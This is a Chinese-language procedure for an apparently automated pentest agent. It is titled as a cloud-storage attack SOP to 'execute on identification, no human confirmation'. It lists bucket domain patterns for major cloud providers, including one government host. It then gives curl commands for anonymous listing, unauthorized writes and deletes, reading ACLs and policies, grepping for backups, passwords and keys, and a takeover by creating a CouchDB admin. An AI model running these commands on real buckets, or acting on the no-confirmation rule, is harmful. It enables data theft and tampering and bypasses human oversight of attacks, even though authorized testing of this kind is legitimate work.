# 云存储自动攻击 SOP（识别即执行，无需人工确认）

## 1. 识别特征（凡 URL/页面/CNAME 出现以下域名模式）
| 云 | 域名模式 |
|----|---------|
| 华为云 OBS | `*.obs.<region>.myhuaweicloud.com` |
| 阿里云 OSS | `*.oss-<region>[-internal].aliyuncs.com` |
| 腾讯云 COS | `*.cos.<region>.myqcloud.com` |
| AWS S3 | `*.s3(.[region]).amazonaws.com` |
| GCS | `*.storage.googleapis.com` |
| Azure Blob | `*.blob.core.windows.net` |
| CF R2 | `*.r2.cloudflarestorage.com` |
| Backblaze B2 | `fNNN.backblazeb2.com` |
| 七牛/又拍 | `*.qnssl.com / *.clouddn.com / *.upaiyun.com` |

子域/页面中直接出现桶名+区域的（如 `esight-euler-os.obs.cn-east-219.mycloud.pj.gov.cn`）→ 拼出完整端点。

## 2. 四步核心验证（全程 marker = 任务ID+随机串，例 `.probe-t65-x7f3a`）
```bash
B=https://<bucket>.<host>
# ① 匿名列举
curl -s "$B/?list-type=2&max-keys=20" | head -c 1500        # 或 GET $B/（老版XML ListBucketResult）
# ② 写入 marker（PUT 200 = 任意写）
curl -s -X PUT --data-binary "pentest-marker" "$B/.probe-t65-x7f3a.txt" -w "%{http_code}"
# ③ 读取复核
curl -s "$B/.probe-t65-x7f3a.txt"
# ④ 删除+复核清场
curl -s -X DELETE "$B/.probe-t65-x7f3a.txt" -w "%{http_code}"   # 204
curl -s -o /dev/null -w "%{http_code}" "$B/.probe-t65-x7f3a.txt" # 404 = 已清除
```
判定：读+写+删闭环 = critical（任意读写删）；仅读 = high（数据泄露面）；仅写 = high（篡改/钓鱼/挂马面）。

## 3. 深化（读写通过后）
```bash
# ACL / 策略（S3 风格）
curl -s "$B/?acl"; curl -s "$B/?policy"; curl -s "$B/?versions&max-keys=20"
# 公共桶内容甄别：列全量 keys 后 grep 高价值目标
curl -s "$B/?list-type=2" | grep -oE '<Key>[^<]+</Key>' | grep -iE 'backup|dump|sql|conf|env|key|password|db|log' | head -20
# 命中敏感 key → 只读下载最小样本证明影响（任务约束允许范围内），脱敏记录
# 桶名 → CNAME 悬挂检查（子域接管关联）：dig <bucket-named-subdomain> + HTTP 探测
```
- 桶内发现 AK/SK、数据库备份、webshell 线索 → 照常 report_finding + 关联深化（凭据复用 SOP）
- CouchDB 风格端点（`/_users/org.couchdb.user:xxx`）→ 匿名建管理员=接管（华为云 OBS 关联服务实证过）

## 4. 写回规约
- finding evidence 必含：①列举回显 ②PUT 状态码+marker 名 ③GET 回读内容 ④DELETE 状态码+复核 404 ⑤（如有）敏感 key 清单（脱敏）
- 备注未做/不可做项（如只读桶无法验证写）
- 全程不触碰桶内真实用户数据内容（只证可达性，样本脱敏）
